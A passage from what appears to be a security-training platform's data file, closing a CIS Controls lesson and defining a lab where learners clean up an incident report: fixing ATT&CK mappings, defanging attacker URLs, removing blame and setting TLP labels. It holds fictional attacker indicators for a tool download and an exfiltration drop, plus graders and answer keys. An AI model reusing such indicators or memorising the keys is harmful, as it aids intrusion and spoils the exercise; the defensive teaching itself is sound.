</tbody></table></div>
<p>The first two are lists, and that is no accident. You cannot update a computer of which you do not know.</p>
<h2 id="s-three-groups">Three groups</h2>
<p>Nobody can do 153 safeguards at once. So there are three <strong>Implementation Groups</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Group</th>
<th>Safeguards</th>
<th>For whom</th>
</tr>
</thead>
<tbody><tr>
<td><strong>IG1</strong></td>
<td>56</td>
<td>Everybody. Small companies with little knowledge of security. It stops the usual attacks that are aimed at nobody in particular</td>
</tr>
<tr>
<td><strong>IG2</strong></td>
<td>56 + 74 = 130</td>
<td>Companies with several departments, own people for it, sensitive data</td>
</tr>
<tr>
<td><strong>IG3</strong></td>
<td>130 + 23 = 153</td>
<td>Companies with security experts, whose failure would hurt many people, and which are interesting for very capable attackers</td>
</tr>
</tbody></table></div>
<p>A larger group always contains the smaller one. CIS calls IG1 <em>essential cyber hygiene</em>: like washing your hands.</p>
<h2 id="s-checking-with-data">Checking with data</h2>
<p>&quot;Do you lock old accounts?&quot; Everybody says yes. A list says the truth. <code>awk</code> can compare the fields of a CSV file. The heading is line 1, so begin with <code>NR &gt; 1</code>:</p>
<pre><code>awk -F, &#39;NR &gt; 1 {n += $4} END {print n}&#39; FILE            add up column 4
awk -F, &#39;NR &gt; 1 &amp;&amp; $4 &gt; 15&#39; FILE                         lines where column 4 is larger than 15
awk -F, &#39;NR &gt; 1 &amp;&amp; $3 &lt; &quot;2026-10-04&quot;&#39; FILE               dates before a day (YYYY-MM-DD can be compared like text)
awk -F, &#39;NR &gt; 1 &amp;&amp; ($4 &gt; 15 || $4 == 0)&#39; FILE | wc -l    two conditions with &quot;or&quot;, and count
</code></pre>
<p>Which programs are not allowed? Compare two sorted lists. <code>comm -23</code> shows what is only in the first one:</p>
<pre><code>comm -23 &lt;(tail -n +2 ~/audit/programs.csv | cut -d, -f2 | sort -u) ~/audit/allowed.txt
</code></pre>
<p>Take care with special values. In the list of laptops, 0 minutes does not mean &quot;at once&quot;. It means &quot;never&quot;.</p>
<h2 id="s-five-safeguards-at-harbourline">Five safeguards at Harbourline</h2>
<p><strong>2.3, unauthorised software.</strong> Remove what is not allowed, or write down an exception. Look at it every month.</p>
<p><strong>5.3, dormant accounts.</strong> An account that nobody has used for 45 days is locked or deleted. It belongs to somebody who has left, or to a program that does not exist any more. Nobody notices when a stranger uses it.</p>
<pre><code>sudo usermod -L dylan        lock: the password does not work any more
sudo passwd -l dylan         does the same
sudo passwd -S dylan         state: L is locked, P has a password
</code></pre>
<p>(Somebody with an SSH key could still sign in. To close that way as well, set an expiry date: <code>sudo usermod -e 1 dylan</code>.)</p>
<p><strong>5.2, passwords.</strong> At least 14 characters. If there is a second proof, 8 are enough. On Linux, this stands in <code>/etc/security/pwquality.conf</code>:</p>
<pre><code>sudo sed -i &#39;s/^minlen = .*/minlen = 14/&#39; /etc/security/pwquality.conf
</code></pre>
<p>It counts for new passwords. Old ones stay until they are changed.</p>
<p><strong>4.3, screen lock.</strong> After 15 minutes at the latest, on telephones after 2.</p>
<p><strong>8.10, keeping logs.</strong> At least 90 days. On Linux, <strong>logrotate</strong> moves full log files out of the way and deletes old ones. A file such as <code>/etc/logrotate.d/portal</code> says how often (<code>weekly</code>) and how many old files stay (<code>rotate 4</code>). Four weeks are 28 days. That is too short: many attacks are noticed only after months.</p>
<p>This safeguard belongs to the second group. We do it all the same, because it costs only one number.</p>
<h2 id="s-from-the-check-to-a-plan">From the check to a plan</h2>
<p>A check without a plan makes people sad. So finish with an order: what costs only hours comes first. What belongs to IG1 and costs money or needs a date comes this year. What nobody could look after comes later.</p>
<p>You can also go the other way, and ask for a past attack: which safeguard would have stopped it, and where? CIS publishes tables that connect the safeguards with ATT&amp;CK and with the CSF.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.cisecurity.org/controls" target="_blank" rel="noopener noreferrer">CIS Critical Security Controls</a></li>
<li><a href="https://www.cisecurity.org/controls/implementation-groups" target="_blank" rel="noopener noreferrer">CIS: Implementation Groups</a></li>
<li><a href="https://www.cisecurity.org/controls/cis-controls-navigator" target="_blank" rel="noopener noreferrer">CIS Controls Navigator: all safeguards, with their connections to other frameworks</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"10-attack-report",title:"A report that others can use",summary:"Martin has written a report about the night on WS-12. It is honest, angry, full of old numbers, and with live links to the attacker. Turn it into something that a manager, a partner and a colleague can work with.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["report","mitre att&ck","defanging","tlp","estimative language","markdown","sed","awk"],objectives:["Write a finding as behaviour, technique and evidence","Correct a wrong mapping","Make a table from a CSV file","Defang addresses before you pass them on","Choose the right TLP label","Say how sure you are"],standards:{mitre_attack:["T1110.001","T1133","T1685","T1105","T1053.005","T1136.001","T1560.001","T1567.002"],nist:["SP 800-61r3"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["terminal","mapper","dossier","atlas","editor","report","guide"],open:["terminal"],banner:!1,notify:{title:"Can this go out like that?",body:"Paige: Martin has written down everything about the night on WS-12. It should go to Mary, to Northgate Foods and to the harbour association. But I do not think it can go out like that. Have a look at the folder report.",icon:"report"},files:[{path:"/home/learner/report/draft.md",age:0,content:`# The night on WS-12

Date: 18 November 2026

## What happened

Martin made a stupid mistake in the router, and so the laptop WS-12 was open to the internet.
Somebody guessed the password of Mary, which was much too weak as always.
He loaded his tool from http://203.0.113.50/kit and packed the documents.
Then he sent them to https://box.cloudstore.example/u/8841/ and was gone.

## Who did it

This was certainly a foreign state.

## What we do now

More security.
`},{path:"/home/learner/report/iocs-raw.txt",age:0,content:`203.0.113.50
198.51.100.77
http://203.0.113.50/kit
https://box.cloudstore.example/u/8841/
`},{path:"/home/learner/report/README",age:0,content:`draft.md       the report as Martin wrote it. final.md shall become the good version
iocs-raw.txt   addresses of the attacker, live
mapping.csv    is written by the Mapping Table
`}],frames:{resume:{map:{map:["guess","door","def","out"]},people:{files:[{path:"~/report/final.md",content:`# The night on WS-12

Date: 18 November 2026

## What happened

A wrong rule in the router was not noticed, and so the laptop WS-12 was open to the internet.
Somebody guessed the password of Mary, which was much too weak.
He loaded his tool from http://203.0.113.50/kit and packed the documents.
Then he sent them to https://box.cloudstore.example/u/8841/ and was gone.

## Who did it

This was certainly a foreign state.

## What we do now

More security.
`}]},links:{files:[{path:"~/report/final.md",content:`# The night on WS-12

Date: 18 November 2026

## What happened

A wrong rule in the router was not noticed, and so the laptop WS-12 was open to the internet.
Somebody guessed the password of Mary, which was much too weak.
He loaded his tool from hxxp://203.0.113.50/kit and packed the documents.
Then he sent them to hxxps://box.cloudstore.example/u/8841/ and was gone.

## Who did it

This was certainly a foreign state.

## What we do now

More security.
`}]}},map:{title:"Table of Martin",lead:"Martin has filled in the numbers by heart. Four of the nine are wrong or old. Read the lines, and correct them.",file:"~/report/mapping.csv",rows:[{id:"guess",time:"01:12",what:"41 passwords tried on the account mary, one after the other",src:"Security, 4625",start:"T1110.003",want:"T1110.001",yes:"One account, many passwords.",no:{"T1110.003":"Spraying is one password for many accounts. Here it is one account and many passwords."}},{id:"door",time:"01:21",what:"Sign-in from the internet through Remote Desktop",src:"Security, 4624",start:"T1021.001",want:"T1133",yes:"He came from outside.",no:{"T1021.001":"This is the way from one computer inside to the next. He came from the internet: Initial Access.","T1078.003":"Right as an addition. But the line is about the open service."}},{id:"def",time:"01:23",what:"A new exception in the antivirus for C:\\Users\\Public",src:"Defender, 5007",start:"T1562.001",want:"T1685",yes:"The new number since April 2026."},{id:"tool",time:"01:24",what:"kit.exe is loaded from 203.0.113.50",src:"Security, 4688",start:"T1105",want:"T1105"},{id:"task",time:"01:26",what:"A scheduled task starts kit.exe every morning",src:"Security, 4698",start:"T1053.005",want:"T1053.005"},{id:"acc",time:"01:27",what:"A new local account svc_print",src:"Security, 4720",start:"T1136.001",want:"T1136.001"},{id:"pack",time:"01:40",what:"Documents are packed into m.zip with tar.exe",src:"Security, 4688",start:"T1560.001",want:"T1560.001"},{id:"out",time:"01:43",what:"m.zip goes to a public storage service",src:"Security, 4688",start:"T1041",want:"T1567.002",yes:"Not on the way of the orders, but to a normal service.",no:{T1041:"Then the data would go to the server from which the orders come. Here it is a storage service in the cloud."}},{id:"del",time:"01:46",what:"m.zip is deleted on the laptop",src:"Security, 4688",start:"T1070.004",want:"T1070.004"}]}},risk:{dossier:{title:"Before it goes out",judge:"Your choice",empty:"Choose a question.",items:[{id:"sentence",name:"One finding, three versions",sub:"Which one can others use?",tabs:[{t:"Versions",body:'A: "The attacker used T1053.005."\n\nB: "He installed something so that he could come back."\n\nC: "At 01:26 the attacker created the scheduled task `Tide Update Check`, which starts `kit.exe` every morning at 06:00 (Scheduled Task, T1053.005). Evidence: event 4698 on WS-12."'}],ask:[{id:"d",label:"Which version is the best one?",options:["A","B","C"],want:["C"],yes:"Time, action, purpose, number, evidence. Everybody finds what he needs.",no:{A:"A number alone says what kind of thing it was. What did he do here, when, and how do you know?",B:"Understandable, but nobody can search for it, check it or build an alarm from it."}}]},{id:"sure",name:"How sure are we?",sub:'"This was certainly a foreign state"',tabs:[{t:"What we know",body:`- The sign-ins came from 198.51.100.77, a rented server.
- He worked between 01:00 and 02:00.
- The same tool and the same address were seen at Calder Marine.
- Nobody knows a name.`}],ask:[{id:"d",label:"Which sentence may stand in the report?",options:["This was certainly a foreign state.","It is likely that the attack belongs together with the one on Calder Marine, because address and tool are the same. We do not know who sits behind it.","Perhaps it was somebody, perhaps not."],want:["It is likely that the attack belongs together with the one on Calder Marine, because address and tool are the same. We do not know who sits behind it."],yes:"A word for the certainty, a reason for it, and a clear limit.",no:"What do you know, what do you conclude from it, and what do you not know?"}]},{id:"tlpall",name:"Version 1: for the harbour association",sub:"Who may read it?",tabs:[{t:"The wish",body:"The way of working and the addresses of the attacker shall go to all members of the association, and they may pass them on to other companies of the harbour. But it shall not stand on a public website."}],ask:[{id:"d",label:"Which label?",options:["TLP:CLEAR","TLP:GREEN","TLP:AMBER","TLP:AMBER+STRICT","TLP:RED"],want:["TLP:GREEN"],yes:"Green: within the community, but not in public.",no:"Members may pass it on in the harbour, but not to the whole world."}]},{id:"tlpnorth",name:"Version 2: for Northgate Foods",sub:"Their data were in the documents",tabs:[{t:"The wish",body:"The names of the files that were stolen. Northgate shall inform the people in its own company who need to know, and its own customers if they are affected. Nobody else."}],ask:[{id:"d",label:"Which label?",options:["TLP:CLEAR","TLP:GREEN","TLP:AMBER","TLP:AMBER+STRICT","TLP:RED"],want:["TLP:AMBER"],yes:"Amber: the organisation and its clients, on a need-to-know basis.",no:"Their own company, and their customers. With +STRICT, the customers would be left out."}]},{id:"tlpred",name:"Version 3: for Mary, in the meeting",sub:"About a colleague",tabs:[{t:"The wish",body:"Something about the private situation of a colleague that came up during the investigation. Only for the three people in the room."}],ask:[{id:"d",label:"Which label?",options:["TLP:CLEAR","TLP:GREEN","TLP:AMBER","TLP:AMBER+STRICT","TLP:RED"],want:["TLP:RED"],yes:"Red: only for the people who are there. Better say it, and do not write it.",no:"Who may hear it? Only the people in the room."}]}]}}},report:{title:"Page 1 for Mary",intro:"The first page. Mary has two minutes before her next meeting. Fill it in with what you know.",fields:[{label:"What happened? One sentence",options:["A stranger used several ATT&CK techniques from the tactics Initial Access to Exfiltration","A stranger got into the laptop of Mary at night and stole documents","There was an incident with IT relevance"],accept:["A stranger got into the laptop of Mary at night and stole documents"],wrong:"Mary has two minutes. Which sentence would she repeat correctly?"},{label:"How did he get in?",options:["Through a hole in Windows that nobody knew","Through remote access that was open to the internet, with a guessed password","Through an infected mail"],accept:["Through remote access that was open to the internet, with a guessed password"],wrong:"Look at the first two lines of the table."},{label:"How long was he there? In minutes",placeholder:"Minutes",accept:["25","25 minutes"],wrong:"From the sign-in at 01:21 to the last trace at 01:46."},{label:"How many of his nine steps did we notice while they happened?",placeholder:"Number",accept:["0","none","zero"],wrong:"Did any alarm ring in that night? Nobody noticed anything until the morning."},{label:"What do we do first?",options:["Buy more security","Second proof for remote access, and close it to the internet","A new laptop for Mary"],accept:["Second proof for remote access, and close it to the internet"],wrong:"Which measure helps against the first two steps at the same time?"}],success:'Mary reads it, and asks one question: when is it done? Paige: "This is the first report from us that she has read to the end."'},checks:[{id:"read",title:"Read the draft of Martin, `~/report/draft.md`",type:"simulated_state",condition:"read(/home/learner/report/draft.md)",see:{t:"For whom is it?",id:"s-for-whom-is-it"},near:[{k:"prog",name:"cat"}],hints:["The file is in <code>~/report</code>.","<code>cat ~/report/draft.md</code>"],learnHtml:"Martin wrote this at four in the afternoon after a bad night, and it shows. Read it once like Mary, once like the security team of Northgate, and once like somebody who shall repair the laptop. What is missing for each of them?",answer:{cmds:["cat ~/report/draft.md"]},titleHtml:"Read the draft of Martin, <code>~/report/draft.md</code>"},{id:"sentence",title:"What does a good finding look like? Choose the best of three versions in **Before it goes out**",type:"simulated_state",condition:"case.sentence == ok",see:{t:"A finding with ATT&CK",id:"s-a-finding-with-att-ck"},near:[{k:"if",cond:"case.sentence == open",html:"Imagine you get this sentence from another company. Could you look for the same thing in your own logs?"}],hints:["Open <code>Before it goes out</code>, first entry.","Which version has a time, an action, a purpose, a number and a piece of evidence?","Version <code>C</code>."],learnHtml:"There are two ways to use ATT&amp;CK badly: only numbers, or no numbers at all. Three versions of the same finding lie on the table. Look for the one with which another team could check whether the same thing happened to them.",answer:{steps:["Version <code>C</code>."]},titleHtml:"What does a good finding look like? Choose the best of three versions in <strong>Before it goes out</strong>"},{id:"map",title:"Repair the table: four numbers in the **Mapping Table** are wrong or old",type:"simulated_state",condition:"map.n == 9",see:{t:"A finding with ATT&CK",id:"s-a-finding-with-att-ck"},near:[{k:"if",cond:"map.n == 8",html:"One is left. Look for the red mark."},{k:"if",cond:"map.n >= 6",html:"Good. Go on with the lines that have a red mark."}],hints:["The lines with a red mark are the ones to look at. Two of them are twins from lab 4.","One password for many, or many for one? From inside, or from the internet? Which number has replaced T1562.001? And does the data go to his own server, or to a storage service?","<code>T1110.001</code>, <code>T1133</code>, <code>T1685</code> and <code>T1567.002</code>."],learnHtml:"Now the numbers. Martin wrote them down from memory, and he learned them two years ago. A wrong number is worse than none, because the reader looks for the wrong thing. Four of nine must be corrected. Read each line and ask for the goal.",answer:{steps:["<code>T1110.001</code>, <code>T1133</code>, <code>T1685</code> and <code>T1567.002</code>."]},titleHtml:"Repair the table: four numbers in the <strong>Mapping Table</strong> are wrong or old"},{id:"table",title:"Make a Markdown table from `mapping.csv`, with time, number and name, and write it into `~/report/table.md`",type:"simulated_state",condition:"has(/home/learner/report/table.md, /\\|\\s*01:21\\s*\\|\\s*T1133\\s*\\|\\s*External Remote Services\\s*\\|/) && has(/home/learner/report/table.md, /\\|\\s*T1567\\.002\\s*\\|/) && has(/home/learner/report/table.md, /^\\|?\\s*:?-{3,}/m)",see:{t:"A finding with ATT&CK",id:"s-a-finding-with-att-ck"},near:[{k:"if",cond:"exists(/home/learner/report/table.md) && !has(/home/learner/report/table.md, /T1133/)",html:"The table has no T1133. Is the Mapping Table correct already?"},{k:"if",cond:"exists(/home/learner/report/table.md) && !has(/home/learner/report/table.md, /---/)",html:"The second line is missing: <code>|---|---|---|</code>. Without it, Markdown does not see a table."},{k:"prog",name:"awk"}],hints:["A Markdown table has a heading, then a line with <code>|---|---|---|</code>, then the rows.","Write the first two lines with <code>echo</code>, and the rows with <code>awk -F, &#39;NR &gt; 1 {print ...}&#39;</code>.","The whole command stands in the lesson, below <em>A finding with ATT&amp;CK</em>. With <code>&gt;</code> it goes into <code>~/report/table.md</code>."],learnHtml:"A table in the report gives the overview in ten seconds. The Mapping Table has saved your corrected version as CSV. Let the computer turn it into Markdown, because whoever types numbers by hand makes mistakes.",answer:{cmds:["echo '| Time | Technique | Name |' > ~/report/table.md","echo '|---|---|---|' >> ~/report/table.md",`awk -F, 'NR > 1 {print "| " $1 " | " $2 " | " $3 " |"}' ~/report/mapping.csv >> ~/report/table.md`]},titleHtml:"Make a Markdown table from <code>mapping.csv</code>, with time, number and name, and write it into <code>~/report/table.md</code>"},{id:"mit",title:"Recommendations come from the mitigations. Which one is listed for the guessed password *and* for the open door?",detail:"Compare the pages of T1110.001 and T1133 in the **Technique Library**",type:"answer_submitted",prompt:"M....",accept:["M1032","multi-factor authentication"],see:{t:"From the number to the recommendation",id:"s-from-the-number-to-the-recommendation"},near:[{k:"ans",v:"M1027",html:"Password Policies stands only on the page of the guessed password."},{k:"ans",v:"M1035",html:"Limit Access to Resource Over Network stands only on the page of the open door."}],hints:["Open T1110.001 in the library and scroll to <code>Mitigations</code>. Then do the same with T1133.","Only one number stands in both lists.","<strong>M1032</strong>, Multi-factor Authentication."],learnHtml:"&quot;More security&quot;, writes Martin at the end. Mary cannot order that anywhere. Look for a measure that helps against the first two steps at once: the guessed password, and the service that was open. Both pages have a list.",answer:{v:"M1032"},titleHtml:"Recommendations come from the mitigations. Which one is listed for the guessed password <em>and</em> for the open door?",detailHtml:"Compare the pages of T1110.001 and T1133 in the <strong>Technique Library</strong>"},{id:"defang",title:"Make the addresses harmless, so that nobody can click on them: write a defanged copy into `~/report/iocs.txt`",type:"simulated_state",condition:"has(/home/learner/report/iocs.txt, /hxxp:\\/\\/203(\\[\\.\\]|\\.)0(\\[\\.\\]|\\.)113\\[\\.\\]50\\/kit/) && has(/home/learner/report/iocs.txt, /hxxps:\\/\\/box(\\[\\.\\]|\\.)cloudstore\\[\\.\\]example/) && !has(/home/learner/report/iocs.txt, /https?:/) && !has(/home/learner/report/iocs.txt, /\\d\\.\\d+$/m)",see:{t:"Defanging",id:"s-defanging"},near:[{k:"if",cond:"exists(/home/learner/report/iocs.txt) && has(/home/learner/report/iocs.txt, /https?:/)",html:"There is still a live <code>http</code> in the file."},{k:"if",cond:"exists(/home/learner/report/iocs.txt) && !has(/home/learner/report/iocs.txt, /\\[\\.\\]/)",html:"The points need brackets as well: <code>[.]</code>"},{k:"prog",name:"sed"}],hints:["<code>sed</code> can do both replacements in one command, separated by a semicolon.","A point is a special sign in sed. Write <code>\\.</code> when you mean a real point.","<code>sed &#39;s/http/hxxp/; s/\\./[.]/g&#39; ~/report/iocs-raw.txt &gt; ~/report/iocs.txt</code>"],learnHtml:"The addresses of the attacker must go out, because the others shall look for them. But as they stand there, every mail program makes links of them. Pull their teeth: <code>http</code> becomes <code>hxxp</code>, and points get brackets.",answer:{cmds:["sed 's/http/hxxp/; s/\\./[.]/g' ~/report/iocs-raw.txt > ~/report/iocs.txt"]},titleHtml:"Make the addresses harmless, so that nobody can click on them: write a defanged copy into <code>~/report/iocs.txt</code>"},{id:"people",title:"Write `~/report/final.md`: the text of the draft, but without blaming anybody. No *Martin*, no *stupid*, no *as always*, and the router stays in",type:"simulated_state",condition:"exists(/home/learner/report/final.md) && !has(/home/learner/report/final.md, /martin|stupid|as always/i) && has(/home/learner/report/final.md, /router/i) && has(/home/learner/report/final.md, /WS-12/)",see:{t:"Without blame",id:"s-without-blame"},near:[{k:"if",cond:"exists(/home/learner/report/final.md) && !has(/home/learner/report/final.md, /router/i)",html:"The router is gone as well. But it is the cause, so it must stay in."},{k:"if",cond:"exists(/home/learner/report/final.md) && has(/home/learner/report/final.md, /as always/)",html:"&quot;As always&quot; is still there. That is a reproach, not a fact."},{k:"if",cond:"exists(/home/learner/report/final.md) && has(/home/learner/report/final.md, /martin/i)",html:"The name still stands there. Write what happened, not who did it."},{k:"prog",name:"sed"},{k:"prog",name:"cp"}],hints:["Copy the draft and change it with an editor, or replace the words with <code>sed</code>.","The words <code>Martin</code>, <code>stupid</code> and <code>as always</code> must go. The router is the cause, so it stays.","<code>sed &#39;s/Martin made a stupid mistake in the router/A wrong rule in the router was not noticed/; s/ as always//&#39; ~/report/draft.md &gt; ~/report/final.md</code>"],learnHtml:"Martin is angry with himself, and a little with Mary. In the report this helps nobody. What was the cause? A rule in the router that nobody else has checked. Make a new file, <code>final.md</code>, in which this stands, and in which no person is blamed.",answer:{cmds:["sed 's/Martin made a stupid mistake in the router/A wrong rule in the router was not noticed/; s/ as always//' ~/report/draft.md > ~/report/final.md"]},titleHtml:"Write <code>~/report/final.md</code>: the text of the draft, but without blaming anybody. No <em>Martin</em>, no <em>stupid</em>, no <em>as always</em>, and the router stays in"},{id:"links",title:"In `final.md`, the live links must go as well. Defang them there too",type:"simulated_state",condition:"exists(/home/learner/report/final.md) && has(/home/learner/report/final.md, /hxxp:\\/\\//) && !has(/home/learner/report/final.md, /https?:\\/\\//)",see:{t:"Defanging",id:"s-defanging"},near:[{k:"if",cond:"!exists(/home/learner/report/final.md)",html:"There is no final.md yet."},{k:"prog",name:"sed"}],hints:["Change <code>http</code> to <code>hxxp</code> in <code>final.md</code>.","<code>sed -i</code> changes the file itself. The <code>g</code> at the end changes all places.","<code>sed -i &#39;s/http/hxxp/g&#39; ~/report/final.md</code>"],learnHtml:"The report itself has two live links as well. In a normal text you cannot put brackets around every full stop, or it becomes unreadable. It is enough here to change the beginning of the address.",answer:{cmds:["sed -i 's/http/hxxp/g' ~/report/final.md"]},titleHtml:"In <code>final.md</code>, the live links must go as well. Defang them there too"},{id:"sure",title:"*This was certainly a foreign state.* What may stand there instead?",type:"simulated_state",condition:"case.sure == ok",see:{t:"How sure are you?",id:"s-how-sure-are-you"},near:[{k:"if",cond:"case.sure == open",html:"One of these sentences claims too much, one says nothing. The third one has a reason."}],hints:["Second entry in <code>Before it goes out</code>.","A good sentence has a word for the certainty, a reason and a limit.","The second one: it is likely that it belongs together with Calder Marine, because address and tool are the same. Who sits behind it, we do not know."],learnHtml:"&quot;This was certainly a foreign state.&quot; It sounds strong, and it is the weakest sentence of the whole report. If a reader asks &quot;how do you know that?&quot;, there is no answer. Look at what you really know.",answer:{steps:["The second one: it is likely that it belongs together with Calder Marine, because address and tool are the same.","Who sits behind it, we do not know."]},titleHtml:"<em>This was certainly a foreign state.</em> What may stand there instead?"},{id:"cert",title:"Take the sentence with *certainly* out of `final.md`, and write which version of ATT&CK you used",detail:"The library has version 20.2",type:"simulated_state",condition:"exists(/home/learner/report/final.md) && !has(/home/learner/report/final.md, /certainly/i) && has(/home/learner/report/final.md, /ATT&CK[^\\n]*20(\\.2)?\\b/i)",see:{t:"How sure are you?",id:"s-how-sure-are-you"},near:[{k:"if",cond:"exists(/home/learner/report/final.md) && !has(/home/learner/report/final.md, /certainly/i)",html:"The sentence is gone. Now the version of ATT&amp;CK."},{k:"if",cond:"exists(/home/learner/report/final.md) && has(/home/learner/report/final.md, /ATT&CK/)",html:"The version is there. The sentence with &quot;certainly&quot; still has to go."},{k:"prog",name:"sed"},{k:"prog",name:"echo"}],hints:["<code>sed -i &#39;/certainly/d&#39; FILE</code> deletes every line with this word.","<code>echo &#39;...&#39; &gt;&gt; ~/report/final.md</code> adds a line at the end. Take two of these: <code>&gt;&gt;</code>. A single one deletes everything.","<code>echo &#39;Mapped to MITRE ATT&amp;CK for Enterprise, version 20.2.&#39; &gt;&gt; ~/report/final.md</code>"],learnHtml:"Now bring your report into order. The sentence with &quot;certainly&quot; goes out. And a line comes in that will save somebody a lot of time in two years: with which version of ATT&amp;CK did you work?",answer:{cmds:["sed -i '/certainly/d' ~/report/final.md","echo 'Mapped to MITRE ATT&CK for Enterprise, version 20.2.' >> ~/report/final.md"]},titleHtml:"Take the sentence with <em>certainly</em> out of <code>final.md</code>, and write which version of ATT&amp;CK you used",detailHtml:"The library has version 20.2"},{id:"tlp",title:"Three versions for three readers. Give each one its **TLP** label",type:"simulated_state",condition:"case.tlpall == ok && case.tlpnorth == ok && case.tlpred == ok",see:{t:"Who may read it?",id:"s-who-may-read-it"},near:[{k:"if",cond:"case.tlpnorth == open",html:"They shall also inform their customers. +STRICT would forbid that."},{k:"if",cond:"case.tlpall == ok && case.tlpnorth == ok",html:"The last one: who may hear it?"}],hints:["The three entries that begin with <code>Version</code> in <code>Before it goes out</code>.","A community, an organisation with its clients, or only the people in the room?","Association: <code>TLP:GREEN</code>. Northgate: <code>TLP:AMBER</code>. Meeting: <code>TLP:RED</code>."],learnHtml:"Three readers get three versions. Each of them must know how far he may pass it on. If nobody says anything, one of them puts it on a website, and another one does not even dare to tell his own boss.",answer:{steps:["Association: <code>TLP:GREEN</code>.","Northgate: <code>TLP:AMBER</code>.","Meeting: <code>TLP:RED</code>."]},titleHtml:"Three versions for three readers. Give each one its <strong>TLP</strong> label"},{id:"page",title:"Now page 1 for Mary: fill in the **Incident Report**",type:"simulated_state",condition:"report.ok",see:{t:"For whom is it?",id:"s-for-whom-is-it"},near:[{k:"if",cond:"case.tlpred == ok",html:"Count the minutes from the sign-in at 01:21 to the last trace at 01:46."}],hints:["Open the <code>Incident Report</code>. Use your table for the times.","In: 01:21. Last trace: 01:46. And did an alarm ring in that night?","Got into the laptop and stole documents. Open remote access with a guessed password. <code>25</code> minutes. <code>0</code> steps noticed. Second proof first, and close it to the internet."],learnHtml:"At last the page that is written at the end and read at the beginning. Mary has two minutes. No numbers of techniques, no jargon. What happened, how, how long, what we did not see, and what comes first.",answer:{steps:["Got into the laptop and stole documents.","Open remote access with a guessed password.","<code>25</code> minutes.","<code>0</code> steps noticed.","Second proof first, and close it to the internet."]},titleHtml:"Now page 1 for Mary: fill in the <strong>Incident Report</strong>"}],flags:[],quiz:[{id:"q1",prompt:"What belongs to a good finding with ATT&CK?",options:["The number, because everything else can be looked up","The number and the name of the group","A picture of the whole matrix, with the field marked in red","What he did, when, the technique, and the evidence"],correct:3,explanation:"The number connects your text with others. The behaviour and the evidence make it true.",promptHtml:"What belongs to a good finding with ATT&amp;CK?",optionsHtml:["The number, because everything else can be looked up","The number and the name of the group","A picture of the whole matrix, with the field marked in red","What he did, when, the technique, and the evidence"],explHtml:"The number connects your text with others. The behaviour and the evidence make it true."},{id:"q2",prompt:"Why do you write `hxxp://203[.]0[.]113[.]50/kit` in a report?",options:["So that the attacker cannot find his address in the report","Because the server speaks another protocol","It is the official way to write IPv4 addresses since 2024","So that nobody opens it by accident, not even a program"],correct:3,explanation:"Mail programs turn addresses into links and scanners open them. Defanged, it is only text.",promptHtml:"Why do you write <code>hxxp://203[.]0[.]113[.]50/kit</code> in a report?",optionsHtml:["So that the attacker cannot find his address in the report","Because the server speaks another protocol","It is the official way to write IPv4 addresses since 2024","So that nobody opens it by accident, not even a program"],explHtml:"Mail programs turn addresses into links and scanners open them. Defanged, it is only text."},{id:"q3",prompt:"A document has the label TLP:AMBER. To whom may you pass it on?",options:["In your own organisation and to its clients, if they need to know","To nobody at all","To everybody who asks politely","To the whole community, but not in public"],correct:0,explanation:"Community would be GREEN, only the organisation AMBER+STRICT, only the people present RED.",promptHtml:"A document has the label TLP:AMBER. To whom may you pass it on?",optionsHtml:["In your own organisation and to its clients, if they need to know","To nobody at all","To everybody who asks politely","To the whole community, but not in public"],explHtml:"Community would be GREEN, only the organisation AMBER+STRICT, only the people present RED."},{id:"q4",prompt:'"Martin made a stupid mistake." What is wrong with this sentence in a report?',options:["It names a person instead of the cause","It is too short",'Martin should have written "I"',"Mistakes must never be mentioned in a report, because of the insurance"],correct:0,explanation:'Better: "A rule in the router opened the laptop to the internet. Nobody checks such changes." Now something can be repaired.',promptHtml:"&quot;Martin made a stupid mistake.&quot; What is wrong with this sentence in a report?",optionsHtml:["It names a person instead of the cause","It is too short","Martin should have written &quot;I&quot;","Mistakes must never be mentioned in a report, because of the insurance"],explHtml:"Better: &quot;A rule in the router opened the laptop to the internet. Nobody checks such changes.&quot; Now something can be repaired."},{id:"q5",prompt:"What does the word *likely* need in a report?",options:["The signature of the management, so that nobody else is responsible","A reason: what makes it likely?","Nothing, it is clear by itself","A percentage with two places after the point"],correct:1,explanation:'"Likely, because address and tool are the same." With the reason, a reader can check your thought.',promptHtml:"What does the word <em>likely</em> need in a report?",optionsHtml:["The signature of the management, so that nobody else is responsible","A reason: what makes it likely?","Nothing, it is clear by itself","A percentage with two places after the point"],explHtml:"&quot;Likely, because address and tool are the same.&quot; With the reason, a reader can check your thought."}],groups:[{title:"The draft",checks:["read","sentence","map","table"]},{title:"What can go out",checks:["mit","defang","people","links"]},{title:"How sure, and for whom",checks:["sure","cert","tlp","page"]}],walk:`<ol>
<li><code>cat ~/report/draft.md</code></li>
<li>Version C: time, action, purpose, number, evidence.</li>
<li>T1110.001, T1133, T1685 and T1567.002.</li>
<li>The command with <code>awk</code> above.</li>
<li>M1032, Multi-factor Authentication.</li>
<li>The command with <code>sed</code> above.</li>
<li><code>sed &#39;s/Martin made a stupid mistake in the router/A wrong rule in the router was not noticed/; s/ as always//&#39; ~/report/draft.md &gt; ~/report/final.md</code></li>
<li><code>sed -i &#39;s/http/hxxp/g&#39; ~/report/final.md</code></li>
<li>Likely, with a reason, and with a limit.</li>
<li><code>sed -i &#39;/certainly/d&#39; ~/report/final.md</code>, then <code>echo &#39;Mapped to MITRE ATT&amp;CK for Enterprise, version 20.2.&#39; &gt;&gt; ~/report/final.md</code></li>
<li>Association: GREEN. Northgate: AMBER. Meeting: RED.</li>
<li>Page 1: got in at night and stole documents, open remote access with a guessed password, 25 minutes, 0 noticed, second proof first.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How a finding with ATT&amp;CK is written</li>
<li>To turn a mapping into a table and into recommendations</li>
<li>To make dangerous addresses harmless before you pass them on</li>
<li>To say who may read it, and how sure you are</li>
</ul>
<h2 id="s-for-whom-is-it">For whom is it?</h2>
<p>The best investigation is worth nothing if nobody understands the report. And a report always has several readers:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Reader</th>
<th>Wants to know</th>
<th>Gets</th>
</tr>
</thead>
<tbody><tr>
<td>Management</td>
